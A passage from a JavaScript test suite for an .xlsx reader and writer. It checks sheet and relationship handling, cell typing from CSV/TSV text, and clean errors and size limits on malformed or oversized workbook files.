  assert.deepEqual(lines(res), ["1: a\tb", "2: 3\t\t\t4\t5", "5: \t2", "6: 6\t\t\t", "9: 9"].map((l) => l.replace(/\t+$/, "")).map((l) => (l === "6: 6" ? "6: 6" : l)));
  assert.equal(res.sheets[0].used, "A1:E9");
});

test("a sheet whose cells have no values: an empty sheet, however it is styled", T, () => {
  const xml = "<row r=\"1\"><c r=\"A1\" s=\"1\"/><c r=\"B1\" t=\"s\"/><c r=\"C1\"><v/></c></row><row r=\"2\" ht=\"30\"/>";
  const res = readXlsx(mini([{ name: "S", xml }]));
  assert.equal(res.sheets[0].used, null);
  assert.equal(res.sheets[0].rows, 0);
  assert.deepEqual(res.selected[0].lines, []);
  assert.equal(res.selected[0].range, null);
  assert.ok(res.notes.some((n) => /Sheet "S" is empty/.test(n)));
});

test("relationship targets: relative, absolute, ../, other case, another folder; the workbook not at xl/", T, () => {
  const row = "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row>";
  // a workbook in another folder, found through _rels/.rels, a sheet reached with ../ and one with /abs
  const buf = mini([
    { name: "One", xml: row, target: "../other/Sheet1.XML", partName: "other/sheet1.xml" },
    { name: "Two", xml: "<row r=\"1\"><c r=\"A1\"><v>2</v></c></row>", target: "/abs/sheet2.xml", partName: "abs/sheet2.xml" },
    { name: "Three", xml: "<row r=\"1\"><c r=\"A1\"><v>3</v></c></row>", target: "./sub/../sheet3.xml", partName: "book/sheet3.xml" },
    { name: "Four", xml: "<row r=\"1\"><c r=\"A1\"><v>4</v></c></row>", target: "worksheets/My%20Sheet.xml", partName: "book/worksheets/My Sheet.xml" },
  ], { wbDir: "book", rootTarget: "/book/Workbook.xml" });
  const res = readXlsx(buf);
  assert.deepEqual(res.selected.map((s) => s.lines[0].text), ["1", "2", "3", "4"]);
  assert.deepEqual(res.sheets.map((s) => s.name), ["One", "Two", "Three", "Four"]);
});

test("without _rels/.rels the default workbook path is tried; with a dangling target too", T, () => {
  const base = mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row>" }]);
  const z = readZip(base);
  const noRels = writeZip(z.names.filter((n) => n !== "_rels/.rels").map((n) => ({ name: n, data: z.get(n) })));
  assert.deepEqual(text(noRels), ["1: 1"]);
  const dangling = mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row>" }], { rootTarget: "nowhere/book.xml" });
  assert.deepEqual(text(dangling), ["1: 1"]);
  const moved = mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row>" }], { wbDir: "data" });
  const zz = readZip(moved);
  const broken = writeZip(zz.names.filter((n) => n !== "_rels/.rels").map((n) => ({ name: n, data: zz.get(n) })));
  throwsX(() => readXlsx(broken), /no workbook part/);
});

test("part names in another case", T, () => {
  const buf = mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\" t=\"s\"><v>0</v></c></row>" }], { sst: sst("cased"), parts: {} });
  const z = readZip(buf);
  const renamed = writeZip(z.names.map((n) => ({ name: n.replace(/^xl\//, "XL/").replace("worksheets", "Worksheets").replace("sharedStrings", "SHAREDSTRINGS"), data: z.get(n) })));
  assert.deepEqual(text(renamed), ["1: cased"]);
});

test("a sheet with no part, a missing relationship, a chart sheet and a dialog sheet", T, () => {
  const buf = mini([
    { name: "Data", xml: "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row>" },
    { name: "Gone", xml: "", part: false },
    { name: "Chart", type: "chartsheet", target: "chartsheets/sheet1.xml", partName: "xl/chartsheets/sheet1.xml", full: "<chartsheet xmlns=\"" + NS + "\"/>" },
    { name: "Dialog", type: "dialogsheet", target: "dialogsheets/sheet1.xml", partName: "xl/dialogsheets/sheet1.xml", full: "<dialogsheet xmlns=\"" + NS + "\"/>" },
  ]);
  const z = readZip(buf);
  // a fifth sheet whose r:id has no relationship
  const wb = z.text("xl/workbook.xml").replace("</sheets>", "<sheet name=\"Lost\" sheetId=\"9\" r:id=\"rId99\"/></sheets>");
  const patched = writeZip(z.names.map((n) => ({ name: n, data: n === "xl/workbook.xml" ? wb : z.get(n) })));
  const res = readXlsx(patched);
  assert.deepEqual(res.sheets.map((s) => [s.name, s.rows]), [["Data", 1], ["Gone", 0], ["Chart", 0], ["Dialog", 0], ["Lost", 0]]);
  assert.deepEqual(res.selected.map((s) => s.name), ["Data", "Gone"], "worksheets are read; a chart sheet, a dialog sheet and a sheet with no relationship are not");
  assert.ok(res.notes.some((n) => /"Chart" is a chart sheet/.test(n)));
  assert.ok(res.notes.some((n) => /"Dialog" is a dialog sheet/.test(n)));
  assert.ok(res.notes.some((n) => /"Gone" has no data/.test(n)));
  assert.ok(res.notes.some((n) => /"Lost" has no data/.test(n)));
  assert.deepEqual(readXlsx(patched, { sheet: "Chart" }).selected[0].lines, []);
});

test("hidden and very hidden sheets, and a workbook where every sheet is hidden", T, () => {
  const row = "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row>";
  const buf = mini([{ name: "Shown", xml: row }, { name: "Hid", xml: row, state: "hidden" }, { name: "Very", xml: row, state: "veryHidden" }]);
  const res = readXlsx(buf);
  assert.deepEqual(res.sheets.map((s) => s.state), ["visible", "hidden", "veryHidden"]);
  assert.deepEqual(res.selected.map((s) => s.name), ["Shown"]);
  assert.ok(res.notes.some((n) => /"Very" is very hidden/.test(n)));
  assert.deepEqual(readXlsx(buf, { sheet: "very" }).selected.map((s) => s.name), ["Very"]);
  const all = readXlsx(mini([{ name: "H", xml: row, state: "hidden" }]));
  assert.deepEqual(all.selected, []);
  assert.ok(all.notes.some((n) => /Every sheet.*hidden/.test(n)));
});

test("charts, pictures and comments are counted and said, not read", T, () => {
  const xdr = "http://schemas.openxmlformats.org/drawingml/2006/spreadsheetDrawing";
  const drawing = "<xdr:wsDr xmlns:xdr=\"" + xdr + "\" xmlns:c=\"c\"><xdr:twoCellAnchor><xdr:graphicFrame><a:graphic><a:graphicData><c:chart r:id=\"rId1\"/></a:graphicData></a:graphic></xdr:graphicFrame></xdr:twoCellAnchor>" +
    "<xdr:twoCellAnchor><xdr:graphicFrame><c:chart/></xdr:graphicFrame></xdr:twoCellAnchor><xdr:twoCellAnchor><xdr:pic/></xdr:twoCellAnchor><xdr:twoCellAnchor><xdr:sp/></xdr:twoCellAnchor></xdr:wsDr>";
  const comments = "<comments xmlns=\"" + NS + "\"><commentList><comment ref=\"A1\"><text><t>hi</t></text></comment></commentList></comments>";
  const buf = mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row>" }, { name: "Plain", xml: "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row>" }], { parts: {
    "xl/worksheets/_rels/sheet1.xml.rels": "<Relationships xmlns=\"" + NS_PKG + "\"><Relationship Id=\"a\" Type=\"" + REL + "drawing\" Target=\"../drawings/drawing1.xml\"/><Relationship Id=\"b\" Type=\"" + REL + "comments\" Target=\"../comments1.xml\"/><Relationship Id=\"c\" Type=\"" + REL + "hyperlink\" Target=\"http://x\" TargetMode=\"External\"/></Relationships>",
    "xl/drawings/drawing1.xml": drawing,
    "xl/comments1.xml": comments,
  } });
  const res = readXlsx(buf);
  assert.ok(res.notes.includes("Sheet \"S\" also has 2 charts, 1 picture and 1 comment, which are not shown."), res.notes.join("|"));
  assert.equal(res.notes.filter((n) => /"Plain"/.test(n)).length, 0);
});

test("hidden rows and columns are shown, with a note", T, () => {
  const buf = mini([{ name: "S", head: "<cols><col min=\"2\" max=\"3\" hidden=\"1\"/><col min=\"9\" max=\"9\" hidden=\"1\"/></cols>", xml: "<row r=\"1\"><c r=\"A1\"><v>1</v></c><c r=\"D1\"><v>4</v></c></row><row r=\"2\" hidden=\"1\"><c r=\"A2\"><v>2</v></c></row>" }]);
  const res = readXlsx(buf);
  assert.deepEqual(lines(res), ["1: 1\t\t\t4", "2: 2"]);
  assert.ok(res.notes.some((n) => /1 hidden row and 2 hidden columns \(their cells are shown\)/.test(n)), res.notes.join("|"));
});

test("merged ranges that touch the returned range", T, () => {
  const buf = mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\"><v>1</v></c><c r=\"D4\"><v>1</v></c></row>", tail: "<mergeCells count=\"3\"><mergeCell ref=\"A1:B2\"/><mergeCell ref=\"C3:D4\"/><mergeCell ref=\"H8\"/></mergeCells>" }]);
  assert.deepEqual(readXlsx(buf).selected[0].merged, ["A1:B2", "C3:D4"]);
  assert.deepEqual(readXlsx(buf, { range: "A1:B1" }).selected[0].merged, ["A1:B2"]);
});

test("the used range comes from the cells, not from the dimension tag", T, () => {
  const buf = mini([{ name: "S", head: "<dimension ref=\"A1:Z999\"/>", xml: "<row r=\"3\"><c r=\"C3\"><v>1</v></c></row>" }]);
  const res = readXlsx(buf);
  assert.equal(res.sheets[0].used, "C3");
  assert.equal(res.selected[0].range, "C3");
});

test("damaged XML in a sheet gives what can be read; in the workbook it is an error", T, () => {
  const buf = mini([{ name: "S", full: "<worksheet><sheetData><row r=\"1\"><c r=\"A1\"><v>1</v></c><c r=\"B1\"><v>2" }]);
  assert.deepEqual(text(buf), ["1: 1\t2"]);
  const junk = mini([{ name: "S", full: "this is not xml at all" }]);
  assert.deepEqual(readXlsx(junk).selected[0].lines, []);
  const bad = mini([{ name: "S", xml: "" }], { parts: { "xl/workbook.xml": "garbage with no tags" } });
  throwsX(() => readXlsx(bad), /damaged/);
  const wrongRoot = mini([{ name: "S", xml: "" }], { parts: { "xl/workbook.xml": "<notaworkbook/>" } });
  throwsX(() => readXlsx(wrongRoot), /not a workbook/);
});

// ---------- hostile input ----------

const zipOf = (parts) => writeZip(Object.entries(parts).map(([name, data]) => ({ name, data })));

test("not a ZIP, empty, text, and the other Office kinds get a message that says what to do", T, () => {
  throwsX(() => readXlsx(Buffer.alloc(0)), /empty/);
  throwsX(() => readXlsx(Buffer.from("a,b\n1,2\n")), /not an \.xlsx.*plain text.*CSV/);
  throwsX(() => readXlsx(Buffer.from([0, 1, 2, 3, 4, 5, 6, 7, 8, 9])), /not an \.xlsx.*save it as \.xlsx/);
  throwsX(() => readXlsx(Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.alloc(600)])), /older Excel file \(\.xls\) or a password-protected.*save it as \.xlsx.*without a password/);
  const docx = zipOf({
    "[Content_Types].xml": "<Types xmlns=\"x\"><Override PartName=\"/word/document.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml\"/></Types>",
    "_rels/.rels": "<Relationships xmlns=\"" + NS_PKG + "\"><Relationship Id=\"rId1\" Type=\"" + REL + "officeDocument\" Target=\"word/document.xml\"/></Relationships>",
    "word/document.xml": "<w:document xmlns:w=\"w\"/>",
  });
  throwsX(() => readXlsx(docx), /Word document \(\.docx\), not an Excel workbook/);
  const pptx = zipOf({
    "[Content_Types].xml": "<Types xmlns=\"x\"><Override PartName=\"/ppt/presentation.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml\"/></Types>",
    "_rels/.rels": "<Relationships xmlns=\"" + NS_PKG + "\"><Relationship Id=\"rId1\" Type=\"" + REL + "officeDocument\" Target=\"ppt/presentation.xml\"/></Relationships>",
    "ppt/presentation.xml": "<p:presentation xmlns:p=\"p\"/>",
  });
  throwsX(() => readXlsx(pptx), /PowerPoint presentation \(\.pptx\), not an Excel workbook/);
  throwsX(() => readXlsx(zipOf({ "word/document.xml": "<w:document xmlns:w=\"w\"/>" })), /Word document/);
  throwsX(() => readXlsx(zipOf({ "xl/workbook.bin": "BIFF12", "[Content_Types].xml": "<Types/>" })), /Excel Binary Workbook \(\.xlsb\).*save it as \.xlsx|open it in Excel and save it as \.xlsx/);
  throwsX(() => readXlsx(zipOf({ mimetype: "application/vnd.oasis.opendocument.spreadsheet", "content.xml": "<office:document-content/>" })), /OpenDocument/);
  throwsX(() => readXlsx(zipOf({ "hello.txt": "hi" })), /no workbook part/);
  throwsX(() => readXlsx(Buffer.concat([Buffer.from([0x50, 0x4b, 0x05, 0x06]), Buffer.alloc(18)])), /xlsx/);
});

test("a damaged ZIP, an encrypted entry and a truncated file are errors with a message", T, () => {
  const good = buildXlsx("a,b\n1,2");
  throwsX(() => readXlsx(good.subarray(0, good.length - 40)), /damaged|ZIP/);
  const flipped = Buffer.from(good);
  flipped[good.indexOf(Buffer.from("workbook.xml")) + 40] ^= 0x55;
  assert.throws(() => readXlsx(flipped), XlsxError);
  throwsX(() => readXlsx(good.subarray(0, 100)), /damaged/);
});

test("a part that claims 100 MB is refused at once", T, () => {
  const buf = Buffer.from(buildXlsx("a,b\n1,2"));
  // the central directory entry of sheet1.xml: its uncompressed size
  const at = buf.indexOf(Buffer.from("xl/worksheets/sheet1.xml"), buf.indexOf(Buffer.from([0x50, 0x4b, 0x01, 0x02])));
  const cent = buf.lastIndexOf(Buffer.from([0x50, 0x4b, 0x01, 0x02]), at);
  buf.writeUInt32LE(100 * 1024 * 1024, cent + 24);
  const t0 = Date.now();
  throwsX(() => readXlsx(buf), /damaged/);
  assert.ok(Date.now() - t0 < 2000, "refused cheaply");
});

test("cyclic and dangling relationships, thousands of repeated ids and sheets", T, () => {
  // sheet1's relationships point at the sheet itself (as a drawing, as comments) and at a part that is not there
  const buf = mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row>" }], { parts: {
    "xl/worksheets/_rels/sheet1.xml.rels": "<Relationships xmlns=\"" + NS_PKG + "\"><Relationship Id=\"a\" Type=\"" + REL + "drawing\" Target=\"sheet1.xml\"/><Relationship Id=\"b\" Type=\"" + REL + "comments\" Target=\"sheet1.xml\"/><Relationship Id=\"c\" Type=\"" + REL + "drawing\" Target=\"gone.xml\"/><Relationship Id=\"a\" Type=\"" + REL + "drawing\" Target=\"gone.xml\"/></Relationships>",
    "xl/_rels/workbook.xml.rels": "<Relationships xmlns=\"" + NS_PKG + "\"><Relationship Id=\"rId1\" Type=\"" + REL + "worksheet\" Target=\"worksheets/sheet1.xml\"/><Relationship Id=\"rId1\" Type=\"" + REL + "worksheet\" Target=\"worksheets/sheet1.xml\"/><Relationship Id=\"rId2\" Type=\"" + REL + "worksheet\" Target=\"../xl/workbook.xml\"/></Relationships>",
  } });
  assert.deepEqual(text(buf), ["1: 1"]);
  // many sheets that all point at the same part
  const many = mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row>" }]);
  const z = readZip(many);
  const sheets = Array.from({ length: 5000 }, (x, i) => "<sheet name=\"S" + i + "\" sheetId=\"" + (i + 1) + "\" r:id=\"rId1\"/>").join("");
  const wb = z.text("xl/workbook.xml").replace(/<sheets>.*<\/sheets>/, "<sheets>" + sheets + "</sheets>");
  const patched = writeZip(z.names.map((n) => ({ name: n, data: n === "xl/workbook.xml" ? wb : z.get(n) })));
  const t0 = Date.now();
  const res = readXlsx(patched);
  assert.equal(res.sheets.length, LIMITS.listSheets);
  assert.ok(res.notes.some((n) => /lists 5000 sheets; only the first 1000/.test(n)));
  assert.ok(Date.now() - t0 < 10000, "bounded time");
});

test("a cell at XFD1048576 costs what its cells cost", T, () => {
  const buf = mini([{ name: "Far", xml: "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row><row r=\"1048576\"><c r=\"XFD1048576\" t=\"inlineStr\"><is><t>far</t></is></c></row>" }]);
  const t0 = Date.now();
  const res = readXlsx(buf);
  assert.ok(Date.now() - t0 < 1000);
  assert.deepEqual(res.sheets[0], { index: 1, name: "Far", state: "visible", used: "A1:XFD1048576", rows: 1048576, cols: 16384 });
  const s = res.selected[0];
  assert.deepEqual(s.lines, [{ row: 1, text: "1" }], "the far cell is beyond the 256 columns shown");
  assert.equal(s.truncated.cols, true);
  assert.match(s.truncated.message, /Only 256 columns are shown \(A to IV\).*column IW/);
  const far = readXlsx(buf, { range: "XFD1048576" }).selected[0];
  assert.deepEqual(far.lines, [{ row: 1048576, text: "far" }]);
  assert.equal(far.range, "XFD1048576");
  const wide = readXlsx(buf, { maxCols: 16384 }).selected[0];
  assert.equal(wide.lines[1].text.split("\t").length, 16384);
  assert.equal(wide.truncated, null);
});

test("too many cells: the scan stops, the result says so", T, () => {
  const rows = [];
  for (let r = 1; r <= 400; r++) {
    let cells = "";
    for (let c = 1; c <= 10; c++) cells += "<c r=\"" + colName(c) + r + "\"><v>" + r + "</v></c>";
    rows.push("<row r=\"" + r + "\">" + cells + "</row>");
  }
  const buf = mini([{ name: "Big", xml: rows.join("") }]);
  const keep = [LIMITS.scanCells, LIMITS.cells];
  try {
    LIMITS.scanCells = 1000;
    const res = readXlsx(buf);
    assert.equal(res.selected[0].truncated.cells, true);
    assert.match(res.selected[0].truncated.message, /larger than this tool reads \(more than 1000 cells/);
    assert.equal(res.selected[0].lines.length, 100);
    assert.match(res.notes.join("|"), /Sheet "Big" is larger than this tool reads/);
    LIMITS.scanCells = keep[0];
    LIMITS.cells = 500;
    const cut = readXlsx(buf).selected[0];
    assert.equal(cut.truncated.cells, true);
    assert.match(cut.truncated.message, /more cells than one read returns \(500\).*smaller range/);
    assert.equal(cut.lines.length, 50);
    assert.equal(cut.range, "A1:J50");
  } finally {
    LIMITS.scanCells = keep[0];
    LIMITS.cells = keep[1];
  }
});

test("a huge shared string table is read for the strings that are used, and bounded", T, () => {
  const n = 300000;
  const items = [];
  for (let i = 0; i < n; i++) items.push("<si><t>s" + i + "</t></si>");
  const buf = mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\" t=\"s\"><v>0</v></c><c r=\"B1\" t=\"s\"><v>" + (n - 1) + "</v></c><c r=\"C1\" t=\"s\"><v>" + n + "</v></c></row>" }], { sst: "<sst xmlns=\"" + NS + "\">" + items.join("") + "</sst>" });
  assert.deepEqual(text(buf), ["1: s0\ts299999"]);
  const keep = LIMITS.sharedStrings;
  try {
    LIMITS.sharedStrings = 1000;
    const res = readXlsx(buf);
    assert.deepEqual(lines(res), ["1: s0"]);
    assert.match(res.notes.join("|"), /shared string table.*very large/);
  } finally {
    LIMITS.sharedStrings = keep;
  }
});

test("an empty ZIP and a ZIP with an unreadable workbook name give errors, not crashes", T, () => {
  throwsX(() => readXlsx(Buffer.from([0x50, 0x4b, 0x05, 0x06, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0])), /xlsx|ZIP/);
  assert.throws(() => readXlsx("not a buffer"), XlsxError);
  assert.throws(() => readXlsx(null), XlsxError);
  assert.throws(() => readXlsx(buildXlsx("a"), 5), XlsxError);
});

// ---------- writing: the text format ----------

test("parseSheetsText: sheets, headings, and where text before the first heading goes", T, () => {
  assert.deepEqual(parseSheetsText("a,b\n1,2"), { sheets: [{ name: "Sheet1", rows: [["a", "b"], [1, 2]] }] });
  assert.deepEqual(parseSheetsText(""), { sheets: [{ name: "Sheet1", rows: [] }] });
  assert.deepEqual(parseSheetsText("## Only\nx"), { sheets: [{ name: "Only", rows: [["x"]] }] });
  assert.deepEqual(parseSheetsText("# One\na\n## Two\nb\n\n## Three  \n"), { sheets: [{ name: "One", rows: [["a"]] }, { name: "Two", rows: [["b"]] }, { name: "Three", rows: [] }] });
  assert.deepEqual(parseSheetsText("lead\n## Next\nz").sheets.map((s) => s.name), ["Sheet1", "Next"], "text before the first heading is Sheet1");
  assert.deepEqual(parseSheetsText("\n\n## Next\nz").sheets.map((s) => s.name), ["Next"], "blank lines before the first heading are nothing");
  assert.deepEqual(parseSheetsText("### three hashes\n").sheets[0].rows, [["### three hashes"]], "only # and ## are headings");
  assert.deepEqual(parseSheetsText("##\nx").sheets[0].rows, [["##"], ["x"]], "## with no name is a row");
  assert.deepEqual(parseSheetsText("\uFEFFa\r\nb\rc").sheets[0].rows, [["a"], ["b"], ["c"]], "a byte order mark and any line ending");
});

test("parseSheetsText: CSV, TSV, quoting, blank lines and trimming", T, () => {
  assert.deepEqual(parseSheetsText("a, b ,\"c, d\",\"e \"\"q\"\" f\",\" keep \"").sheets[0].rows, [["a", "b", "c, d", "e \"q\" f", " keep "]]);
  assert.deepEqual(parseSheetsText("\"two\nlines\",x").sheets[0].rows, [["two\nlines", "x"]], "a quoted line break stays in its cell");
  assert.deepEqual(parseSheetsText("a\tb c\t\"d\te\"\n  x  \t y ").sheets[0].rows, [["a", "b c", "d\te"], ["x", "y"]], "tab-separated when there is a tab, with quotes too");
  assert.deepEqual(parseSheetsText("a,b\n\n\nc\n\n\n").sheets[0].rows, [["a", "b"], [], [], ["c"]], "blank lines are empty rows, except at the end");
  assert.deepEqual(parseSheetsText("a,b,,\n,,c,,").sheets[0].rows, [["a", "b"], [null, null, "c"]]);
  assert.deepEqual(parseSheetsText("x,y\n## S2\na\tb").sheets.map((s) => s.rows), [[["x", "y"]], [["a", "b"]]], "each sheet picks its own delimiter");
  assert.deepEqual(parseSheetsText("a,\"b\"  ,c").sheets[0].rows, [["a", "b", "c"]], "spaces around a quoted cell");
  assert.deepEqual(parseSheetsText("x,  \"q,1\" ,y").sheets[0].rows, [["x", "q,1", "y"]]);
  assert.deepEqual(parseSheetsText("a,\"\",b").sheets[0].rows, [["a", null, "b"]], "an empty quoted cell is empty");
  // a heading inside a quoted cell is not a heading
  assert.deepEqual(parseSheetsText("a,\"line one\n## not a sheet\nline three\"\n## Real\nz").sheets.map((s) => s.name), ["Sheet1", "Real"]);
  throwsX(() => parseSheetsText("a,\"never closed\nb"), /Sheet "Sheet1", row 1.*quote.*never closed/);
  throwsX(() => parseSheetsText("ok\nx,\"abc\"def"), /row 2.*text right after the closing quote/);
  throwsX(() => parseSheetsText(5), /string/);
});

test("parseSheetsText: how a cell is typed, in order", T, () => {
  // the cell in the middle of a row, so that an empty one is still there
  const cell = (s) => parseSheetsText("x\ty\tz\nq\t" + s + "\tz").sheets[0].rows[1][1];
  // empty, apostrophe, formula
  assert.equal(cell(" "), null);
  assert.equal(cell("'"), null, "a lone apostrophe is nothing");
  assert.equal(cell("'007"), "007");
  assert.equal(cell("'2026-01-15"), "2026-01-15");
  assert.equal(cell("'=SUM(A1)"), "=SUM(A1)");
  assert.equal(cell("''x"), "'x");
  assert.deepEqual(cell("=SUM(A1:A3)"), { formula: "SUM(A1:A3)" });
  assert.deepEqual(cell("= 1+1 "), { formula: " 1+1" });
  assert.equal(cell("="), "=", "a lone = is text");
  // booleans
  assert.equal(cell("TRUE"), true);
  assert.equal(cell("false"), false);
  assert.equal(cell("True"), true);
  assert.equal(cell("TRUEISH"), "TRUEISH");
  // numbers
  for (const [s, n] of [["0", 0], ["-5", -5], ["12", 12], ["1.5", 1.5], ["-0.25", -0.25], [".5", 0.5], ["-.5", -0.5], ["1e5", 1e5], ["1E-5", 1e-5], ["2.5e+3", 2500], ["1e300", 1e300], ["1.7976931348623157e308", 1.7976931348623157e308]]) {
    assert.equal(cell(s), n, s);
  }
  for (const s of ["007", "1,234.50", "+5", "0x1F", "Infinity", "-Infinity", "NaN", "1e999", "5.", "1_000", "1 000", "--1", "1.2.3", "٣", "12abc", ".", "-", "e5", "00", "01.5"]) {
    assert.equal(cell(s), s, s + " stays text");
  }
  assert.equal(cell("123456789012345"), 123456789012345);
  assert.equal(cell("9007199254740991"), 9007199254740991);
  assert.equal(cell("12345678901234567890"), "12345678901234567890", "a whole number that a spreadsheet number cannot hold stays text");
  assert.equal(cell("-1234567890123456789"), "-1234567890123456789");
  assert.equal(cell("0.12345678901234567890123"), 0.12345678901234568, "a decimal keeps what a double can");
  // dates
  assert.deepEqual(cell("2026-01-15"), { date: "2026-01-15" });
  assert.deepEqual(cell("2026-01-15T08:26:51"), { date: "2026-01-15T08:26:51" });
  assert.deepEqual(cell("2026-01-15 08:26"), { date: "2026-01-15 08:26" });
  assert.deepEqual(cell("2024-02-29"), { date: "2024-02-29" });
  for (const s of ["2026-02-29", "2026-13-01", "2026-00-10", "2026-01-32", "2026-1-5", "26-01-15", "2026-01-15T24:00", "2026-01-15T08:60", "2026-01-15T08:00:60", "2026-01-15Z", "2026-01-15T08:26:51.5", "2026/01/15"]) {
    assert.equal(cell(s), s, s + " is not a date");
  }
  assert.deepEqual(cell("  2026-01-15 "), { date: "2026-01-15" }, "spaces around a cell are trimmed first");
  // a quoted cell is text, always
  assert.equal(cell("\"123\""), "123");
  assert.equal(cell("\"TRUE\""), "TRUE");
  assert.equal(cell("\"=1+1\""), "=1+1");
  assert.equal(cell("\"2026-01-15\""), "2026-01-15");
  assert.equal(cell("\"'x\""), "'x");
  assert.equal(cell("hello"), "hello");
});

// ---------- writing: the workbook ----------

const read = (buf, opts) => readXlsx(buf, opts);

test("buildXlsx: a CSV round trips through readXlsx, with the same layout", T, () => {
  const src = "## Data\nName,Qty,Price,Date,Done\nApple,3,1.25,2026-01-15,TRUE\n\"two\nlines\",007,'=x,1900-02-28,false\n\n,,=SUM(C2:C3)\n## Other\nx\ty\n1\t2";
  const res = read(buildXlsx(src), { formulas: true });
  assert.deepEqual(res.sheets, [
    { index: 1, name: "Data", state: "visible", used: "A1:E5", rows: 5, cols: 5 },
    { index: 2, name: "Other", state: "visible", used: "A1:B2", rows: 2, cols: 2 },
  ]);
  assert.deepEqual(lines(res, 0), [
    "1: Name\tQty\tPrice\tDate\tDone",
    "2: Apple\t3\t1.25\t2026-01-15\tTRUE",
    "3: two\\nlines\t007\t=x\t1900-02-28\tFALSE",
    "5: \t\t=SUM(C2:C3)",
  ], "row numbers in the text are row numbers in the sheet");
  assert.deepEqual(lines(res, 1), ["1: x\ty", "2: 1\t2"]);
  assert.deepEqual(res.selected[0].formulas.map((f) => f.cell + "=" + f.formula), ["C5=SUM(C2:C3)"]);
});

test("buildXlsx: the structure form, every cell kind, and a string is always text", T, () => {
  const buf = buildXlsx({ sheets: [{ name: "K", rows: [
    ["s", "007", "=A1", "2026-01-15", "TRUE", "1", "'q"],
    [1.5, true, false, { date: "2026-01-15" }, { date: "2026-01-15T08:26:51" }, { formula: "SUM(A2:A2)" }, null],
    [undefined, "", { formula: "=B2" }],
  ] }] });
  const res = read(buf, { formulas: true });
  assert.deepEqual(lines(res), [
    "1: s\t007\t=A1\t2026-01-15\tTRUE\t1\t'q",
    "2: 1.5\tTRUE\tFALSE\t2026-01-15\t2026-01-15T08:26:51\t=SUM(A2:A2)",
    "3: \t\t=B2",
  ]);
  const z = readZip(buf);
  const sheet = z.text("xl/worksheets/sheet1.xml");
  assert.match(sheet, /<c r="A1" s="4" t="s"><v>0<\/v><\/c>/, "text goes through the shared strings");
  assert.match(sheet, /<c r="A2"><v>1\.5<\/v><\/c>/);
  assert.match(sheet, /<c r="B2" t="b"><v>1<\/v><\/c>/);
  assert.match(sheet, /<c r="D2" s="2"><v>46037<\/v><\/c>/, "a date is a serial with a date style");
  assert.match(sheet, /<c r="E2" s="3"><v>46037\.351979166664<\/v><\/c>|<c r="E2" s="3"><v>46037\.35197916667<\/v><\/c>|<c r="E2" s="3"><v>46037\.351979166[0-9]+<\/v><\/c>/);
  assert.match(sheet, /<c r="F2"><f>SUM\(A2:A2\)<\/f><\/c>/, "a formula has no saved result");
  assert.match(z.text("xl/workbook.xml"), /<calcPr calcId="191029" fullCalcOnLoad="1"\/>/);
  const none = readZip(buildXlsx({ sheets: [{ name: "N", rows: [["a", 1]] }] }));
  assert.doesNotMatch(none.text("xl/workbook.xml"), /calcPr/, "no formula, no calculation on load");
});

test("buildXlsx: the package is complete and well formed", T, () => {
  const buf = buildXlsx("## One\na,b\n1,=A2\n## Résumé & Co\nx\n## Three\n2026-01-15");
  const z = readZip(buf, ".xlsx");
  assert.deepEqual(z.names, ["[Content_Types].xml", "_rels/.rels", "docProps/core.xml", "docProps/app.xml", "xl/workbook.xml", "xl/_rels/workbook.xml.rels", "xl/styles.xml", "xl/sharedStrings.xml",
    "xl/worksheets/sheet1.xml", "xl/worksheets/sheet2.xml", "xl/worksheets/sheet3.xml"]);
  for (const n of z.names) X.parse(z.text(n)); // every part is well-formed
  // every part is typed
  const types = X.parse(z.text("[Content_Types].xml"));
  const overrides = X.kids(types, "Override").map((o) => o.attrs.PartName.slice(1));
  for (const n of z.names) {
    if (n === "[Content_Types].xml" || n.endsWith(".rels")) continue;
    assert.ok(overrides.includes(n), n + " has a content type");
  }
  for (const o of overrides) assert.ok(z.has(o), o + " exists");
  assert.ok(X.kids(types, "Default").some((d) => d.attrs.Extension === "rels"));
  // every relationship target exists, ids are unique
  for (const [rels, base] of [["_rels/.rels", ""], ["xl/_rels/workbook.xml.rels", "xl/"]]) {
    const ids = new Set();
    for (const r of X.kids(X.parse(z.text(rels)), "Relationship")) {
      assert.ok(!ids.has(r.attrs.Id), "duplicate id " + r.attrs.Id);
      ids.add(r.attrs.Id);
      assert.ok(z.has(base + r.attrs.Target), base + r.attrs.Target + " exists");
    }
  }
  // the workbook names its sheets, each with an id of its own
  const wb = X.parse(z.text("xl/workbook.xml"));
  const sheets = X.kids(X.child(wb, "sheets"), "sheet");
  assert.deepEqual(sheets.map((s) => s.attrs.name), ["One", "Résumé & Co", "Three"]);
  assert.equal(new Set(sheets.map((s) => X.relAttr(s, "id"))).size, 3);
  assert.equal(new Set(sheets.map((s) => s.attrs.sheetId)).size, 3);
  // the first sheet only is selected, the first row is bold with a frozen pane
  assert.match(z.text("xl/worksheets/sheet1.xml"), /<sheetView tabSelected="1" workbookViewId="0"><pane ySplit="1" topLeftCell="A2" activePane="bottomLeft" state="frozen"\/>/);
  assert.doesNotMatch(z.text("xl/worksheets/sheet2.xml"), /tabSelected/);
  // the order of the elements in a worksheet, which Excel is strict about
  const order = X.parse(z.text("xl/worksheets/sheet1.xml")).children.map((c) => c.local);
  assert.deepEqual(order, ["dimension", "sheetViews", "sheetFormatPr", "cols", "sheetData", "pageMargins"]);
  // the properties
